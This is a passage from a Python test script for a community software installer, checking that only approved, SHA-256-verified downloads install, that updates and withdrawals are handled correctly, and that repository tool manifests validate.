    got = m.run(c['install'])
    check("a download that isn't the approved one isn't installed", not got and not os.path.exists(p), got)
    put(url, b.getvalue())
    got = m.run(c['install'])
    check('the approved one is, and starts', got and subprocess.run([p], capture_output=True).stdout == b'demo 1.0\n', got)
    ran, real = [], m.install_cli
    m.install_cli = lambda c: ran.append(c['id']) or True
    try:
        m.update_community()
        check('the daily update leaves the approved version alone', ran == [], ran)
        listed(dict(good, version='1.1', tag='v1.1'))
        m.update_community()
        check('…and installs a newer approved one', ran == ['demo-tool'], ran)
        r = listed(dict(good, version='1.2', withdrawn=True))
        ran.clear()
        m.update_community()
        check('withdrawn: still listed where it is installed, never updated', r and ran == [], (r, ran))
    finally:
        m.install_cli = real
    check("…it can't be installed", not m.run(r['cli']['install']))
    check('…and it can be removed, all of it', m.run(r['cli']['remove']) and not os.path.exists(p)
          and not os.path.exists(os.path.join(m.APPS_DIR, 'demo-tool')))
    check('…after which it is gone from the list', listed(dict(good, withdrawn=True)) is None)

    app_ = dict(good, id='demo-app', type='app', command='demo-app', downloads={
        a: dict(file='Demo.AppImage', sha256=good['downloads'][a]['sha256']) for a in m.BOTH})
    r = listed(app_, 'demo-app')
    check('an app: the approved version, address and SHA-256, nothing asked of GitHub',
          r and run(m.latest, r['app'], tmp)[0] == ('1.0', url.replace('demo-1.0.tar.gz', 'Demo.AppImage'),
                                                   ('sha256', app_['downloads'][m.ARCH]['sha256'])), r)
    m.ROWS[:] = ours
    repo_bad = {f: m.community_bad(json.load(open(os.path.join(repo, 'community', 'tools', f))), f[:-5])
                for f in os.listdir(os.path.join(repo, 'community', 'tools')) if f.endswith('.json')}
    check('every approved tool in the repo is in order', not any(repo_bad.values()), repo_bad)
finally:
    for what in ('--kill', '--remove-socketdir'):                 # the signing key's gpg-agent
        subprocess.run(['gpgconf', what] + (['gpg-agent'] if what == '--kill' else []),
                       env=dict(os.environ, GNUPGHOME=signer), stderr=subprocess.DEVNULL)
    shutil.rmtree(tmp, ignore_errors=True)

print(f'\npassed {passed}, failed {failed}')
sys.exit(1 if failed else 0)
